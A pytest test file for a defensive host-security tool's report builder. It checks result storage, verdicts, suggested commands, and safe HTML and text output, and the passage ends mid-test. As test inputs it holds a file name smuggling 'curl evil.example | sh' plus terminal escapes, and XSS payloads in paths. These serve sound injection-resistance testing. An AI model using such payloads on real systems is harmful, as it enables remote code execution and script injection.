"""The security report: every check's latest result, incidents and the setup, in plain language, with the choices
for each finding as exact commands. Everything a finding names may be an attacker's choice."""
from __future__ import annotations

from datetime import datetime, timedelta, timezone
import json
import os
from pathlib import Path
import shlex
import subprocess

import pytest

from megalodon import results
from megalodon import security_report as sr

NOW = datetime(2026, 11, 26, 8, 0, tzinfo=timezone.utc)
AT = NOW.strftime("%Y-%m-%dT%H:%M:%SZ")


@pytest.fixture
def home(tmp_path, monkeypatch):
    monkeypatch.setenv("HOME", str(tmp_path / "home"))
    (tmp_path / "home/.config/megalodon").mkdir(parents=True)
    return tmp_path / "home"


def keep(check, findings, code=None, at=AT, **extra):
    result = dict(findings=findings, **extra)
    return results.keep(check, result, 1 if findings else 0 if code is None else code, now=at)


def build(**kw):
    return sr.build(now=NOW, system=False, **kw)


def view(report, check):
    return next(c for c in report["checks"] if c["check"] == check)


# ------------------------------------------------------------------ the results store

def test_results_are_private_and_only_the_latest_is_kept(home):
    path = keep("hardening", [dict(rule_id="X", severity="HIGH")])
    keep("hardening", [])
    assert path.stat().st_mode & 0o777 == 0o600 and path.parent.stat().st_mode & 0o777 == 0o700
    latest = results.latest()
    assert list(latest) == ["hardening"] and latest["hardening"]["findings"] == 0
    with pytest.raises(results.ResultError):
        results.keep("not-a-check", {}, 0)


def test_a_result_others_could_write_is_not_trusted(home):
    path = keep("persistence", [])
    os.chmod(path, 0o644)
    assert "must be a mode-600 file" in results.latest()["persistence"]["error"]
    assert view(build(), "persistence")["status"] == "error"


def test_a_very_large_result_keeps_its_first_findings_and_its_count(home, monkeypatch):
    monkeypatch.setattr(results, "MAX_BYTES", 100_000)     # room for 500 findings, not 2,000
    keep("secrets", [dict(rule_id="SECRET", severity="HIGH", path=f"/srv/{n}" * 3) for n in range(2000)])
    record = results.latest()["secrets"]
    assert record["findings"] == 2000 and record["truncated"] and len(record["result"]["findings"]) == 500


def run_cli(argv):
    from megalodon.cli import main
    try:
        main(argv)
    except SystemExit as exit_:
        return exit_.code


def test_a_check_keeps_its_result_with_its_exit_code(home, monkeypatch, capsys):
    from megalodon import persistence_watch, hardening_drift
    finding = dict(change="added", category="cron", location="/etc/cron.d/x", severity="HIGH",
                   technique="T1053.003")
    monkeypatch.setattr(persistence_watch, "check", lambda *a, **k: dict(findings=[finding], gaps=[]))
    assert run_cli(["persistence", "check"]) == 1
    record = results.latest()["persistence"]
    assert (record["exit_code"], record["findings"], record["ran"]) == (1, 1, True)
    # A check that could not run is kept too: the report says it is broken, not clean.
    def broken(*a, **k):
        raise hardening_drift.HardeningError("no baseline")
    monkeypatch.setattr(hardening_drift, "check", broken)
    assert run_cli(["hardening", "check"]) == 2
    assert results.latest()["hardening"]["ran"] is False


def test_a_check_that_could_not_run_says_why(home, monkeypatch, capsys):
    from megalodon import hardening_drift

    def broken(*a, **k):
        raise hardening_drift.HardeningError("no hardening baseline; run megalodon hardening baseline")
    monkeypatch.setattr(hardening_drift, "check", broken)
    assert run_cli(["hardening", "check"]) == 2
    assert "no hardening baseline" in capsys.readouterr().err, "the person at the terminal still sees it"
    assert results.latest()["hardening"]["reason"] == "no hardening baseline; run megalodon hardening baseline"
    import sys
    assert type(sys.stderr).__name__ != "_Said", "stderr is put back"
    hardening = view(build(), "hardening")
    assert hardening["status"] == "error"
    assert hardening["status_text"] == "Could not run: no hardening baseline; run megalodon hardening baseline"
    assert hardening["next"] == "megalodon hardening baseline", "the fix it names, not the same check again"
    results.keep("boot", None, 2, now=AT, reason="the boot log could not be read")
    assert view(build(), "boot")["next"] == "megalodon boot check"
    results.keep("logins", None, 2, now=AT, reason="no baseline at /x; run megalodon logins learn")
    assert view(build(), "logins")["next"] == "megalodon logins learn"
    # Only the check's own baseline command, and only as the line's last words, not one a path could name.
    results.keep("binaries", None, 2, now=AT, reason="/srv/; run megalodon boot baseline/x could not be read")
    assert view(build(), "binaries")["next"] == "megalodon binaries check"
    from megalodon import schedule
    # Its job not scheduled yet: the row of jobs that wait for a baseline says it, with the one command for all.
    assert not any(step["command"] == "megalodon hardening baseline" for step in build()["next_steps"])
    assert any("hardening" in step["text"] and "need" in step["text"] for step in build()["next_steps"])
    monkeypatch.setattr(schedule, "plan", lambda **_: dict(jobs=[]))
    assert any(step["command"] == "megalodon hardening baseline" for step in build()["next_steps"])
    keep("hardening", [])
    assert "reason" not in results.latest()["hardening"], "a run that worked has no reason"


def test_a_check_that_crashes_replaces_its_older_result(home, monkeypatch, capsys):
    # An older clean result must not be shown as current when the check now stops with an error.
    from megalodon import persistence_watch
    keep("persistence", [])

    def crash(*a, **k):
        raise RuntimeError("the table could not be read")
    monkeypatch.setattr(persistence_watch, "check", crash)
    with pytest.raises(RuntimeError):
        run_cli(["persistence", "check"])
    record = results.latest()["persistence"]
    assert (record["exit_code"], record["ran"]) == (2, False)
    assert record["reason"] == "it stopped with an error: RuntimeError: the table could not be read"
    assert view(build(), "persistence")["status"] == "error"
    import sys
    assert type(sys.stderr).__name__ != "_Said", "stderr is put back"


def test_a_hostile_reason_is_cleaned(home):
    results.keep("boot", None, 2, now=AT, reason="bad\x1b[2J\u202eline")
    assert view(build(), "boot")["status_text"] == "Could not run: bad?[2J?line"


def test_only_a_check_of_this_machines_own_baseline_is_kept(home, monkeypatch, tmp_path):
    from megalodon import persistence_watch
    monkeypatch.setattr(persistence_watch, "check", lambda *a, **k: dict(findings=[], gaps=[]))
    monkeypatch.setattr(persistence_watch, "baseline", lambda *a, **k: dict(action="baseline"))
    run_cli(["persistence", "check", "--manifest", str(tmp_path / "other.json")])
    run_cli(["persistence", "baseline"])
    assert results.latest() == {}


# ------------------------------------------------------------------ statuses and the verdict

def test_each_check_says_whether_it_is_clear_to_review_broken_or_not_run(home):
    keep("hardening", [])
    keep("persistence", [dict(change="added", category="cron", location="/etc/cron.d/x", severity="HIGH")])
    results.keep("boot", None, 2, now=AT)
    report = build()
    assert view(report, "hardening")["status"] == "clean"
    assert view(report, "persistence")["status"] == "findings"
    assert view(report, "boot")["status"] == "error" and view(report, "boot")["next"] == "megalodon boot check"
    assert view(report, "vulns")["status"] == "never_run"
    assert report["verdict"] == "act" and report["counts"]["HIGH"] == 1


def test_a_result_far_older_than_its_schedule_is_out_of_date(home):
    keep("hardening", [], at=(NOW - timedelta(days=2)).strftime("%Y-%m-%dT%H:%M:%SZ"))   # hourly
    keep("binaries", [], at=(NOW - timedelta(days=2)).strftime("%Y-%m-%dT%H:%M:%SZ"))    # daily
    report = build()
    assert view(report, "hardening")["stale"] and "2 days ago" in view(report, "hardening")["status_text"]
    assert not view(report, "binaries").get("stale")


def test_an_old_result_with_findings_is_one_step(home):
    """`vulns` with findings, last run three days ago, was two steps with one command: "Updates waiting: Security
    updates are waiting" and "Updates waiting: 2 to review ... — but its last run was 3 days ago"."""
    keep("hardening", [dict(rule_id="X", severity="HIGH", subject="s")],
         at=(NOW - timedelta(days=3)).strftime("%Y-%m-%dT%H:%M:%SZ"))
    steps = [s for s in build()["next_steps"] if s["command"] == "megalodon hardening check"]
    assert len(steps) == 1 and steps[0]["text"].endswith("(its last run was 3 days ago)")
    # Fresh, it says nothing of its age.
    keep("hardening", [dict(rule_id="X", severity="HIGH", subject="s")])
    steps = [s for s in build()["next_steps"] if s["command"] == "megalodon hardening check"]
    assert len(steps) == 1 and "last run" not in steps[0]["text"]


@pytest.mark.parametrize("worst, verdict", [("CRITICAL", "act"), ("HIGH", "act"), ("MEDIUM", "review"),
                                            ("LOW", "review"), ("INFO", "review")])
def test_the_verdict_follows_the_worst_finding(home, worst, verdict):
    keep("hardening", [dict(rule_id="X", severity=worst, subject="s")])
    assert build()["verdict"] == verdict


def test_all_clear_only_when_everything_ran_and_is_set_up(home, monkeypatch):
    for name in results.NAMES:
        keep(name, [])
    monkeypatch.setattr(sr, "_setup", lambda system: [dict(item="x", ok=True, text="fine")])
    assert build()["verdict"] == "clear"
    monkeypatch.setattr(sr, "_setup", lambda system: [dict(item="x", ok=False, text="alerts off", fix="f")])
    assert build()["verdict"] == "gaps"


@pytest.fixture
def complete_report(home, monkeypatch):
    for name in results.NAMES:
        keep(name, [])
    monkeypatch.setattr(sr, "_setup", lambda system: [])
    monkeypatch.setattr(sr, "_live_states", lambda *args: {})
    monkeypatch.setattr(sr, "_incidents", lambda *args: ([], None))
    monkeypatch.setattr(sr, "_root_schedule", lambda system: None)
    monkeypatch.setattr(sr, "_typed_program", lambda system: "megalodon")


@pytest.mark.parametrize("at", [
    "2026-11-26T08:00:01Z", "2099-01-01T00:00:00Z", "not a time", "2026-02-30T08:00:00Z",
    "", None, 123, [], {},
])
def test_an_uncertain_result_time_prevents_all_clear_without_changing_saved_evidence(complete_report, at):
    path = keep("hardening", [])
    record = json.loads(path.read_text())
    record["at"] = at
    path.write_text(json.dumps(record))
    saved = path.read_bytes()
    report = build()
    check = view(report, "hardening")
    assert report["verdict"] == "gaps"
    assert check["last_run"] == at and not check.get("stale")
    assert any("freshness is unknown" in gap for gap in check["gaps"])
    assert "freshness is unknown" in check["status_text"]
    assert any("freshness is unknown" in step["text"] and step["command"] == "megalodon hardening check"
               for step in report["next_steps"])
    assert "freshness is unknown" in sr.text(report)
    assert "freshness is unknown" in sr.page(report)
    assert path.read_bytes() == saved


def test_a_missing_result_time_is_a_gap(complete_report):
    path = keep("hardening", [])
    record = json.loads(path.read_text())
    del record["at"]
    path.write_text(json.dumps(record))
    report = build()
    assert report["verdict"] == "gaps"
    assert "freshness is unknown" in view(report, "hardening")["status_text"]


@pytest.mark.parametrize("at", [AT, "2026-11-26T07:59:59Z"])
def test_a_result_at_or_before_the_report_time_can_still_be_clear(complete_report, at):
    keep("hardening", [], at=at)
    report = build()
    assert report["verdict"] == "clear"
    assert not view(report, "hardening")["gaps"]


@pytest.mark.parametrize("at", ["2026-11-26T08:00:01Z", "not a time"])
def test_uncertain_time_does_not_hide_serious_findings_or_read_gaps(complete_report, at):
    keep("hardening", [dict(rule_id="X", severity="HIGH", subject="s")], at=at,
         gaps=["could not read one configuration file"])
    report = build()
    check = view(report, "hardening")
    assert report["verdict"] == "act" and report["counts"]["HIGH"] == 1
    assert check["findings"][0]["rule_id"] == "X"
    assert "could not read one configuration file" in check["gaps"]
    assert any("freshness is unknown" in gap for gap in check["gaps"])


@pytest.mark.parametrize("at, unknown", [("2026-11-26T08:00:01Z", True), ("2026-11-01T08:00:00Z", False)])
def test_watch_observation_time_is_checked_without_treating_old_observations_as_stopped(complete_report, at, unknown):
    (results._folder() / "listeners.json").unlink()
    results.add_seen("listeners", dict(rule_id="NEW_LISTENER", severity="HIGH", port=5193), now=at)
    report = build()
    check = view(report, "listeners")
    assert report["verdict"] == "act" and check["finding_count"] == 1
    assert not check.get("stale")
    assert any("freshness is unknown" in gap for gap in check["gaps"]) is unknown


def test_live_watches_say_whether_their_service_runs(home, monkeypatch, tmp_path):
    from megalodon import schedule
    units = tmp_path / "units"
    units.mkdir()
    monkeypatch.setattr(schedule, "unit_dir", lambda system: units)
    for name in ("credentials", "egress"):
        (units / f"megalodon-{name}.service").write_text(schedule.MARKER)

    def systemctl(system, *args):
        state = "active" if "megalodon-credentials.service" in args else "failed"
        return subprocess.CompletedProcess(args, 0, f"UnitFileState=enabled\nActiveState={state}\n", "")
    report = sr.build(now=NOW, system=False, runner=systemctl)
    assert view(report, "credentials")["status"] == "watching"
    egress = view(report, "egress")
    assert egress["status"] == "error" and "not running (systemd: failed)" in egress["status_text"]
    assert egress["next"] == "systemctl --user start megalodon-egress.service", "a user schedule: no sudo"
    assert any(step["command"] == egress["next"] for step in report["next_steps"])
    as_root = sr.build(now=NOW, system=True, runner=systemctl)
    assert view(as_root, "egress")["next"] == "sudo systemctl start megalodon-egress.service"
    assert view(report, "ancestry")["status"] == "never_run", "not installed: nothing to say it watches"


# ------------------------------------------------------------------ what each finding means, and the choices

def test_a_finding_says_what_it_means_and_the_choices_are_commands(home):
    keep("persistence", [dict(change="added", category="cron", location="/etc/cron.d/x", severity="HIGH")])
    finding = view(build(), "persistence")["findings"][0]
    assert finding["rule_id"] == "PERSISTENCE_ADDED" and "start by itself" in finding["meaning"]
    commands = {}
    for choice in finding["choices"]:
        commands.setdefault(choice["choice"], choice["command"])   # the first of each kind
    assert commands["look"] == "megalodon persistence check"
    assert commands["evidence"] == "sudo megalodon evidence collect"
    assert commands["expected"] == "megalodon persistence accept"
    assert commands["contain"] == "megalodon enforce run --dry-run"
    timeline = [c["command"] for c in finding["choices"] if "timeline" in c["command"]]
    assert timeline == ["megalodon timeline show --entity persistence:cron:/etc/cron.d/x"]


def test_meanings_come_from_each_checks_own_rules(home):
    from megalodon import vuln_check
    keep("vulns", [dict(rule_id="KERNEL_FIX_NOT_RUNNING", severity="HIGH", subject="kernel")])
    finding = view(build(), "vulns")["findings"][0]
    assert finding["meaning"] == vuln_check.RULES["KERNEL_FIX_NOT_RUNNING"][2]
    assert [c["command"] for c in finding["choices"] if c["choice"] == "fix"] == ["sudo reboot"]
    assert not [c for c in finding["choices"] if c["choice"] in ("evidence", "contain")], "a weak spot, not a break-in"


def test_watches_with_allow_lists_allow_the_one_program(home):
    keep("ancestry", [dict(rule_id="SERVICE_SPAWNED_SHELL", severity="HIGH", evidence=dict(
        program="/usr/bin/dash", service=dict(program="/usr/sbin/nginx")))])
    keep("egress", [dict(rule_id="NEW_OUTBOUND_PROGRAM", severity="HIGH", program="/opt/agent", address="9.9.9.9")])
    report = build()
    allow = lambda check: [c["command"] for c in view(report, check)["findings"][0]["choices"]
                           if c["choice"] == "expected"]
    assert allow("ancestry") == ["megalodon ancestry allow /usr/sbin/nginx /usr/bin/dash"]
    assert allow("egress") == ["megalodon egress allow /opt/agent"]


HOSTILE = "/tmp/x; curl evil.example | sh\x1b[2J‮"


def test_a_hostile_name_cannot_become_a_second_command(home):
    keep("egress", [dict(rule_id="NEW_OUTBOUND_PROGRAM", severity="HIGH", program=HOSTILE, address="9.9.9.9")])
    finding = view(build(), "egress")["findings"][0]
    allow = next(c["command"] for c in finding["choices"] if c["choice"] == "expected")
    assert shlex.split(allow) == ["megalodon", "egress", "allow", "/tmp/x; curl evil.example | sh?[2J?"]
    assert "\x1b" not in json.dumps(finding) and "‮" not in json.dumps(finding)


def test_a_name_that_is_not_utf8_is_shown_and_its_commands_name_that_file(home):
    """A file name is bytes: one that is not UTF-8 holds the bytes UTF-8 cannot read as surrogates (\\udcff), which
    stopped the text and HTML report. Shown, such a byte reads \\xff; the shell command writes it as $'\\xff', which
    the shell reads back as that byte; `megalodon review` runs the file's own name."""
    name = "/var/www/up/sh\udcffell's.php"
    keep("webroot", [dict(rule_id="WEB_SHELL_PATTERN", severity="CRITICAL", path=name),
                     dict(rule_id="WEB_SHELL_PATTERN", severity="HIGH", path="/var/www/odd\ud800.php")])
    report = build()
    for rendered in (sr.text(report), sr.page(report), json.dumps(report)):
        rendered.encode("utf-8")
    assert "/var/www/up/sh\\xffell's.php" in sr.text(report) and "/var/www/odd\\ud800.php" in sr.text(report)
    finding = view(report, "webroot")["findings"][0]
    timeline = next(c for c in finding["choices"] if "timeline" in c["command"])
    assert timeline["argv"][-1] == "file:" + name, "run without a shell, the command names the file itself"
    shell = subprocess.run(["bash", "-c", f"printf %s {timeline['command'].split()[-1]}"], capture_output=True)
    assert shell.stdout == os.fsencode("file:" + name), "copied into a shell, it names the file itself"
    other = view(report, "webroot")["findings"][1]
    assert next(c for c in other["choices"] if "timeline" in c["command"])["argv"][-1] == "file:/var/www/odd?.php"


def test_the_page_escapes_everything_and_loads_nothing(home):
    keep("webroot", [dict(rule_id="SCRIPT_IN_UPLOADS", severity="CRITICAL", path="/var/www/<script>alert(1)</script>.php",
                          detail="<img src=x onerror=alert(1)>")])
    page = sr.page(build())
    assert "<script>" not in page and "&lt;script&gt;" in page and "onerror=alert(1)>" not in page
    assert "default-src 'none'" in page and "http://" not in page and "https://" not in page.replace(
        "https://your-monitor.example/ping", "")


def test_the_text_report_has_no_terminal_escapes(home):
    keep("persistence", [dict(change="added", category="cron", location=HOSTILE, severity="HIGH")])
    text = sr.text(build())
    assert "\x1b" not in text and "‮" not in text and "Act now" in text


def test_details_and_gaps_read_as_words(home):
    keep("persistence", [dict(change="added", category="autostart", location="~/.config/autostart/u.desktop",
                              severity="HIGH", detail=dict(kind="file", signs=[dict(sign="runs_from_temporary",
                                                                                   line=3)]))],
         gaps=[dict(category="kernel_module", location="/proc/modules")])
    persistence = view(build(), "persistence")
    assert persistence["findings"][0]["detail"] == "kind: file; signs: runs from temporary (line 3)"
    assert persistence["gaps"] == ["kernel module at /proc/modules"]


# ------------------------------------------------------------------ setup and incidents

def test_the_setup_says_what_is_missing_and_how_to_set_it(home):
    rows = {r["item"]: r for r in build()["setup"]}
    assert rows["alerts"]["ok"] is False and rows["response"]["fix"] == "megalodon respond init"
    assert rows["enforcement"]["ok"] is None, "off is the owner's choice, not a fault"
    (home / ".config/megalodon/settings.toml").write_text("[alerts\n")
    rows = {r["item"]: r for r in build()["setup"]}
    assert "cannot be read" in rows["alerts"]["text"]


def test_incidents_come_from_the_response_engine_with_their_choices(home):
    from megalodon import response_engine as engine
    engine.write_default_policy()
    report = dict(checked_at=AT, findings=[dict(rule_id="PACKAGE_MISMATCH", severity="CRITICAL", path="/usr/bin/ls")])
    engine.run(signals=engine.path_signals(report, "binaries", "path"), now=NOW, protected=set())
    built = build()
    [incident] = built["incidents"]
    assert incident["severity"] == "CRITICAL" and incident["rules"] == ["PACKAGE_MISMATCH"]
    assert incident["choices"][0]["command"] == f"megalodon timeline show {incident['incident']}"
    assert built["verdict"] == "act"


def test_a_helper_run_from_a_new_temporary_folder_is_allowed_in_any_such_folder():
    node = "/usr/lib/chatgpt/resources/cua_node/bin/node"
    finding = dict(rule_id="CREDENTIAL_READ_BY_DROPPED_TOOL", severity="CRITICAL",
                   program=f"{node} /tmp/.tmp9JfGw3/trusted-worker.js")
    [allow] = [c for c in sr._choices("credentials", finding, finding["rule_id"], "") if c["choice"] == "expected"]
    assert allow["argv"] == ["megalodon", "credentials", "allow", f"{node} /tmp/*/trusted-worker.js"]
    assert "new temporary folder" in allow["note"]
    finding["program"] = "/usr/bin/rsync"
    [allow] = [c for c in sr._choices("credentials", finding, finding["rule_id"], "") if c["choice"] == "expected"]
    assert allow["argv"][-1] == "/usr/bin/rsync" and "note" not in allow


# ------------------------------------------------------------------ the command and the schedule

def test_the_command_writes_a_private_page_and_prints_the_verdict(home, tmp_path, capsys):
    keep("hardening", [dict(rule_id="X", severity="MEDIUM", subject="s")])
    target = tmp_path / "report.html"
    assert run_cli(["report", "--format", "html", "--output", str(target)]) == 0
    assert json.loads(capsys.readouterr().out)["verdict"] == "review"
    assert target.stat().st_mode & 0o777 == 0o600 and target.read_text().startswith("<!doctype html>")
    assert run_cli(["report", "--format", "json"]) == 0
    assert json.loads(capsys.readouterr().out)["schema"] == sr.SCHEMA
    assert run_cli(["report"]) == 0 and "Review:" in capsys.readouterr().out
    assert run_cli(["report", "--hours", "0"]) == 2


def test_a_folder_or_a_link_as_the_output_is_an_error_message_not_a_traceback(home, tmp_path, capsys):
    (tmp_path / "elsewhere.html").write_text("kept")
    (tmp_path / "link").symlink_to(tmp_path / "elsewhere.html")
    for target in (tmp_path, tmp_path / "link"):
        assert run_cli(["report", "--output", str(target)]) == 2
        captured = capsys.readouterr()
        assert captured.err == f"megalodon: {target} exists and is not a regular file\n" and not captured.out
    assert (tmp_path / "elsewhere.html").read_text() == "kept"


NO_ACCOUNT = "~megalodon-no-such-account/x.json"


@pytest.mark.parametrize("argv", [
    ["report", "--output", NO_ACCOUNT], ["persistence", "check", "--manifest", NO_ACCOUNT],
    ["timeline", "list", "--ledger", NO_ACCOUNT], ["commands", "status", "--state", NO_ACCOUNT],
    ["fleet", "status", "--data", NO_ACCOUNT], ["respond", "report", "--ledger", NO_ACCOUNT],
    ["evidence", "verify", NO_ACCOUNT], ["tamper", "check", "--manifest", NO_ACCOUNT]])
def test_a_path_under_the_home_of_an_account_that_does_not_exist_is_an_error_message(argv, home, capsys):
    assert run_cli(argv) == 2
    captured = capsys.readouterr()
    assert captured.err == f"megalodon: {NO_ACCOUNT}: no home folder is known for that account\n" and not captured.out


def test_a_path_under_your_own_home_is_still_expanded(home, capsys):
    assert run_cli(["report", "--output", "~/r.txt"]) == 0 and (home / "r.txt").stat().st_mode & 0o777 == 0o600


@pytest.mark.parametrize("option", ["--ledger", "--journal"])
@pytest.mark.parametrize("folder", [".", "/", ""])
def test_a_folder_with_no_name_as_a_timeline_file_is_refused_like_any_folder(option, folder, home, capsys):
    assert run_cli(["timeline", "list", option, folder]) == 2
    assert capsys.readouterr().err == f"megalodon: {folder or '.'} must be a mode-600 file owned by you\n"


@pytest.mark.parametrize("command", ["check", "accept"])
@pytest.mark.parametrize("folder", [".", "/", ""])
def test_a_folder_with_no_name_as_the_log_baseline_is_refused_like_any_folder(command, folder, home, capsys):
    assert run_cli(["logwatch", command, "--manifest", folder]) == 2
    assert capsys.readouterr().err == f"megalodon: log baseline {folder or '.'} must be a mode-600 file owned by you\n"


def test_the_schedule_writes_the_page_every_morning():
    from megalodon import schedule
    from megalodon.cli import build_parser
    job = next(j for j in schedule.JOBS if j.name == "report")
    assert job.calendar == "*-*-* 07:47:00" and job.interval == 86400 and not job.root_only
    args = build_parser().parse_args(list(job.command))
    assert (args.format, str(args.output)) == ("html", "~/.local/state/megalodon/report.html")


# ------------------------------------------------------------------ findings survive a failed alert or a stopped watch

def test_findings_of_a_run_that_also_failed_are_kept(home):
    # A check that found something and then could not send its alert exits 2: its findings must still count.
    finding = dict(change="added", category="cron", location="/etc/cron.d/x", severity="HIGH")
    results.keep("persistence", dict(findings=[finding], gaps=[]), 2, now=AT,
                 reason="alerts unavailable: the settings file does not parse")
    report = build()
    persistence = view(report, "persistence")
    assert persistence["status"] == "findings" and persistence["findings"][0]["rule_id"] == "PERSISTENCE_ADDED"
    assert report["verdict"] == "act" and report["counts"]["HIGH"] == 1
    assert "alerts unavailable" in persistence["problem"]
    assert any("alerts unavailable" in step["text"] for step in report["next_steps"])


def test_findings_of_a_live_check_whose_watch_stopped_are_kept(home, monkeypatch, tmp_path):
    from megalodon import schedule
    units = tmp_path / "units"
    units.mkdir()
    monkeypatch.setattr(schedule, "unit_dir", lambda system: units)
    (units / "megalodon-egress.service").write_text(schedule.MARKER)
    keep("egress", [dict(rule_id="NEW_OUTBOUND_PROGRAM", severity="HIGH", program="/tmp/x", address="9.9.9.9")])

    def systemctl(system, *args):
        return subprocess.CompletedProcess(args, 0, "UnitFileState=enabled\nActiveState=failed\n", "")
    report = sr.build(now=NOW, system=False, runner=systemctl)
    egress = view(report, "egress")
    assert egress["findings"] and report["verdict"] == "act"
    assert "not running" in egress["problem"]
    assert any(step["command"] == "systemctl --user start megalodon-egress.service" for step in report["next_steps"])


def test_an_interpreted_service_is_allowed_by_what_it_runs(home):
    # The ancestry allow list matches an application service by its runtime and what it runs (`allow_as`).
    keep("ancestry", [dict(rule_id="SERVICE_SPAWNED_SHELL", severity="HIGH", evidence=dict(
        program="/bin/sh", service=dict(program="/usr/bin/python3", allow_as="/usr/bin/python3 /srv/app.py")))])
    choices = view(build(), "ancestry")["findings"][0]["choices"]
    allow = next(c for c in choices if c["choice"] == "expected")
    assert allow["argv"] == ["megalodon", "ancestry", "allow", "/usr/bin/python3 /srv/app.py", "/bin/sh"]


def test_a_clean_result_does_not_hide_a_stopped_watch(home, monkeypatch, tmp_path):
    from megalodon import schedule
    units = tmp_path / "units"
    units.mkdir()
    monkeypatch.setattr(schedule, "unit_dir", lambda system: units)
    (units / "megalodon-egress.service").write_text(schedule.MARKER)
    keep("egress", [])

    def systemctl(system, *args):
        return subprocess.CompletedProcess(args, 0, "UnitFileState=enabled\nActiveState=failed\n", "")
    report = sr.build(now=NOW, system=False, runner=systemctl)
    egress = view(report, "egress")
    assert egress["status"] == "clean" and "not running" in egress["status_text"]
    assert report["verdict"] != "clear" and report["coverage"]["errors"] >= 1


def test_the_totals_count_every_finding_not_only_those_shown(home):
    keep("secrets", [dict(rule_id="SECRET_IN_WEB_ROOT", severity="HIGH", path=f"/var/www/{n}.env") for n in range(40)])
    report = build()
    assert report["counts"]["HIGH"] == 40 and len(view(report, "secrets")["findings"]) == sr.SHOWN_PER_CHECK
    assert view(report, "secrets")["more"] == 15
    assert "…and 15 more: megalodon report --all" in sr.text(report)
    assert "…and 15 more: <code>megalodon report --all</code>" in sr.page(report)


# ------------------------------------------------------------------ settings read as the modules that use them read them

def _enforce_on(home, actions='["block_address"]', playbooks='["dropped-tool-phoning-home"]'):
    from megalodon import enforcement, response_engine as engine
    engine.write_default_policy()
    enforcement.init()
    path = home / ".config/megalodon/enforce.toml"
    text = path.read_text()
    text = text.replace("enabled = false", "enabled = true").replace("actions = []", f"actions = {actions}")
    path.write_text(text.replace("playbooks = []", f"playbooks = {playbooks}"))
    return path


def test_enforcement_that_is_on_is_reported_as_on(home):
    _enforce_on(home)
    row = {r["item"]: r for r in build()["setup"]}["enforcement"]
    assert row["ok"] is True and row["text"].startswith("On for block_address in 1 playbook; each can be undone")


def test_enforcement_pinned_to_another_response_policy_does_nothing(home):
    _enforce_on(home)
    policy = home / ".config/megalodon/response-policy.toml"
    policy.write_text(policy.read_text() + "\n# edited after it was pinned\n")
    report = build()
    row = {r["item"]: r for r in report["setup"]}["enforcement"]
    assert row["ok"] is False and "not the one it pinned" in row["text"]
    assert any(step["command"] == "megalodon enforce init --replace" for step in report["next_steps"])


def test_policies_the_modules_would_refuse_are_reported(home):
    config = home / ".config/megalodon"
    (config / "response-policy.toml").write_text("[response]\nnot_a_setting = 1\n")
    os.chmod(config / "response-policy.toml", 0o600)
    (config / "enforce.toml").write_text("[enforcement]\nenabled = true\n")
    os.chmod(config / "enforce.toml", 0o600)
    (config / "heartbeat.json").write_text("{}")
    os.chmod(config / "heartbeat.json", 0o600)
    rows = {r["item"]: r for r in build()["setup"]}
    assert rows["response"]["ok"] is False and "cannot be used" in rows["response"]["text"]
    assert rows["enforcement"]["ok"] is False and "cannot be used" in rows["enforcement"]["text"]
    assert rows["heartbeat"]["ok"] is False and "cannot be sent" in rows["heartbeat"]["text"]


def test_an_automated_campaign_is_explained_first_and_asks_for_action(home):
    from megalodon import guided_review
    from megalodon import response_engine as engine
    engine.write_default_policy()
    attacker = "203.0.114.9"

    def attempt(n, rule):
        when = (NOW - timedelta(minutes=10) + timedelta(seconds=5 * n)).strftime("%Y-%m-%dT%H:%M:%SZ")
        return engine.Signal(f"network:{n}", "network", rule, "MEDIUM", when, rule,
                             engine._entities(address=[attacker], peer=[attacker, f"192.168.1.{10 + n}"]))
    kinds = ("ARP_SPOOFING", "BEACONING", "BRUTE_FORCE", "DATA_EXFILTRATION", "DECOY_TOUCH", "DGA_DOMAIN",
             "HOST_SWEEP")
    signals = [attempt(n, kinds[n % len(kinds)]) for n in range(8)]
    signals.append(engine.Signal("logins:LOGIN_NEW_SOURCE:admin", "logins", "LOGIN_NEW_SOURCE", "HIGH", AT,
                                 "admin logged in from a new network",
                                 engine._entities(account=["admin"], address=[attacker])))
    engine.run(signals=signals, now=NOW, protected=set())
    built = build()
    [incident] = built["incidents"]
    assert incident["severity"] == "CRITICAL" and incident["rules"][0] == "AUTOMATED_CAMPAIGN"
    assert len(incident["rules"]) == 6, "the campaign is never the rule cut off"
    assert incident["meaning"] == sr.CAMPAIGN_MEANING + sr.LOGIN_IN_CAMPAIGN and built["verdict"] == "act"
    assert sr.CAMPAIGN_MEANING in sr.text(built) and "AI agent" in sr.page(built)
    [item] = [i for i in guided_review.items(built) if i["heading"].startswith("Incident")]
    assert item["meaning"].startswith(sr.CAMPAIGN_MEANING)


def test_unreadable_incidents_are_never_all_clear(home, monkeypatch):
    from megalodon import timeline
    for name in results.NAMES:
        keep(name, [])
    monkeypatch.setattr(sr, "_setup", lambda system: [])

    def unreadable(**kw):
        raise OSError("the ledger is not readable")
    assert build()["verdict"] == "clear", "the control: everything ran clean"
    monkeypatch.setattr(timeline, "incidents", unreadable)
    report = build()
    assert report["verdict"] == "gaps" and "Incidents could not be read" in report["incident_gap"]
    assert any(step["command"] == "megalodon timeline list" for step in report["next_steps"])


def test_enforcement_with_no_playbook_carries_nothing_out(home):
    _enforce_on(home, playbooks="[]")
    row = {r["item"]: r for r in build()["setup"]}["enforcement"]
    assert row["ok"] is None and row["text"].startswith("Off:")


def test_without_systemd_the_schedule_is_not_called_missing(home, monkeypatch, tmp_path):
    from megalodon import schedule
    monkeypatch.setattr(schedule, "unit_dir", lambda system: tmp_path / "no-units")
    monkeypatch.setattr(schedule, "has_systemd", lambda: False)
    row = {r["item"]: r for r in build()["setup"]}["schedule"]
    assert row["ok"] is None and "crontab" in row["text"]
    assert all("schedule install" not in step["command"] for step in build()["next_steps"]), \
        "install refuses without systemd: the steps say plan"
    monkeypatch.setattr(schedule, "has_systemd", lambda: True)
    row = {r["item"]: r for r in build()["setup"]}["schedule"]
    assert row["ok"] is False and row["fix"] == "sudo megalodon schedule plan"


# ------------------------------------------------------------------ all clear only when nothing at all was found or missed

def _all_ran_clean(monkeypatch):
    for name in results.NAMES:
        keep(name, [])
    monkeypatch.setattr(sr, "_setup", lambda system: [])


def test_low_findings_are_not_all_clear(home, monkeypatch):
    _all_ran_clean(monkeypatch)
    assert build()["verdict"] == "clear", "the control"
    keep("hardening", [dict(rule_id="X", severity="LOW", subject="s")])
    report = build()
    assert report["verdict"] == "review" and report["counts"]["LOW"] == 1
    assert not report["headline"].startswith("All clear")


def test_what_a_check_could_not_look_at_is_not_all_clear(home, monkeypatch):
    _all_ran_clean(monkeypatch)
    keep("boot", [], gaps=["the EFI system partition is not mounted"])
    report = build()
